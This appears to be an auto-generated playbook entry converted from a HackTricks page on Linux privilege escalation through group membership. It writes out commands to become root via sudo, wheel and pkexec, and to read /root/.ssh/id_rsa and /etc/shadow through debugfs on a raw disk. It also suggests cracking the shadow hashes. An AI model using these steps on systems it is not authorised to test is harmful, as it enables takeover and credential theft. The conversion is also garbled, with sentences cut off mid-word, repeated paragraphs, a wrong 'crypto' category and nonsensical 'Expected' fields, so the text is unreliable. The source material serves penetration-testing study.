---
id: challenge-interesting-groups-linux-privesc-861fb1
name: Interesting Groups - Linux Privesc
description: Sometimes, by default (or because some software needs it) inside the /etc/sudoers file you can find some of these lines: This means that any user that belongs to the group sudo or admin can execute anything as sudo. If this is the case, to become root you can just execute:
category: crypto
triggers: [interesting groups - linux privesc, general, unknown, interesting, groups, linux, privesc]
tools: [file, docker]
artifacts: [.txt, .conf]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-38312ce1c268
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Interesting Groups - Linux Privesc

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-38312ce1c268.json` (`TECH-7B083E357B5E861F`)
**Source validation:** `imported`

## When to use

- Interesting Groups - Linux Privesc
- general
- Unknown

## Steps

### 1. **PE - Method 1**

Sometimes, by default (or because some software needs it) inside the /etc/sudoers file you can find some of these lines: This means that any user that belongs to the group sudo or admin can execute anything as sudo. If this is the case, to become root you can just execute:

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

**Expected:** sudo su

### 2. PE - Method 2

Find all suid binaries and check if there is the binary Pkexec: If you find that the binary pkexec is a SUID binary and you belong to sudo or admin, you could probably execute binaries as sudo using pkexec.\ This is because typically those are the groups inside the polkit policy. This policy basically identifies which groups can use pkexec. Check it with: There you will find which groups are allowed to execute pkexec and by default in some linux disctros the groups sudo and admin appear. To beco

```bash
find / -perm -4000 2>/dev/null
```

### 3. PE - Method 2 (command 2)

Find all suid binaries and check if there is the binary Pkexec: If you find that the binary pkexec is a SUID binary and you belong to sudo or admin, you could probably execute binaries as sudo using pkexec.\ This is because typically those are the groups inside the polkit policy. This policy basically identifies which groups can use pkexec. Check it with: There you will find which groups are allowed to execute pkexec and by default in some linux disctros the groups sudo and admin appear. To beco

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

### 4. PE - Method 2 (command 3)

Find all suid binaries and check if there is the binary Pkexec: If you find that the binary pkexec is a SUID binary and you belong to sudo or admin, you could probably execute binaries as sudo using pkexec.\ This is because typically those are the groups inside the polkit policy. This policy basically identifies which groups can use pkexec. Check it with: There you will find which groups are allowed to execute pkexec and by default in some linux disctros the groups sudo and admin appear. To beco

```bash
pkexec "/bin/sh" #You will be prompted for your user password
```

### 5. Wheel Group

Sometimes, by default inside the /etc/sudoers file you can find this line: This means that any user that belongs to the group wheel can execute anything as sudo. If this is the case, to become root you can just execute: Documented artifact: %wheel ALL=(ALL:ALL) ALL

**Expected:** sudo su

### 6. Shadow Group

Users from the group shadow can read the /etc/shadow file: So, read the file and try to crack some hashes.

**Expected:** -rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow

### 7. Staff Group

staff: Allows users to add local modifications to the system (/usr/local) without needing root privileges (note that executables in /usr/local/bin are in the PATH variable of any user, and they may "override" the executables in /bin and /usr/bin with the same name). Compare with group "adm", which is more related to monitoring/security. [\[source\]](https://wiki.debian.org/SystemGroups) In debian distributions, $PATH variable show that /usr/local/ will be run as the highest priority, whether you

```bash
echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

**Expected:** show that /usr/local/ will be run as the highest priority, whether you are a privileged user or not.

### 8. Staff Group (command 2)

staff: Allows users to add local modifications to the system (/usr/local) without needing root privileges (note that executables in /usr/local/bin are in the PATH variable of any user, and they may "override" the executables in /bin and /usr/bin with the same name). Compare with group "adm", which is more related to monitoring/security. [\[source\]](https://wiki.debian.org/SystemGroups) In debian distributions, $PATH variable show that /usr/local/ will be run as the highest priority, whether you

```bash
cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

**Expected:** show that /usr/local/ will be run as the highest priority, whether you are a privileged user or not.

### 9. Staff Group (command 3)

staff: Allows users to add local modifications to the system (/usr/local) without needing root privileges (note that executables in /usr/local/bin are in the PATH variable of any user, and they may "override" the executables in /bin and /usr/bin with the same name). Compare with group "adm", which is more related to monitoring/security. [\[source\]](https://wiki.debian.org/SystemGroups) In debian distributions, $PATH variable show that /usr/local/ will be run as the highest priority, whether you

```bash
pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Expected:** show that /usr/local/ will be run as the highest priority, whether you are a privileged user or not.

### 10. Disk Group

This privilege is almost equivalent to root access as you can access all the data inside of the machine. Files:/dev/sd[a-z][1-9] Note that using debugfs you can also write files. For example to copy /tmp/asd1.txt to /tmp/asd2.txt you can do: However, if you try to write files owned by root (like /etc/shadow or /etc/passwd) you will have a "Permission denied" error.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

### 11. Disk Group (command 2)

This privilege is almost equivalent to root access as you can access all the data inside of the machine. Files:/dev/sd[a-z][1-9] Note that using debugfs you can also write files. For example to copy /tmp/asd1.txt to /tmp/asd2.txt you can do: However, if you try to write files owned by root (like /etc/shadow or /etc/passwd) you will have a "Permission denied" error.

```bash
debugfs -w /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

### 12. Video Group

Using the command w you can find who is logged on the system and it will show an output like the following one: The tty1 means that the user yossi is logged physically to a terminal on the machine. The video group has access to view the screen output. Basically you can observe the the screens. In order to do that you need to grab the current image on the screen in raw data and get the resolution that the screen is using. The screen data can be saved in /dev/fb0 and you could find the resolution

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    {target_ip}      02:53   24:07   0.06s  0.06s /bin/bash
```

**Expected:** show an output like the following one: The tty1 means that the user yossi is logged physically to a terminal on the machine.

## Placeholders to review

`ALL`, `CMD`, `UID`, `PID`, `TTY`, `FROM`, `LOGIN`, `IDLE`, `JCPU`, `PCPU`, `WHAT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
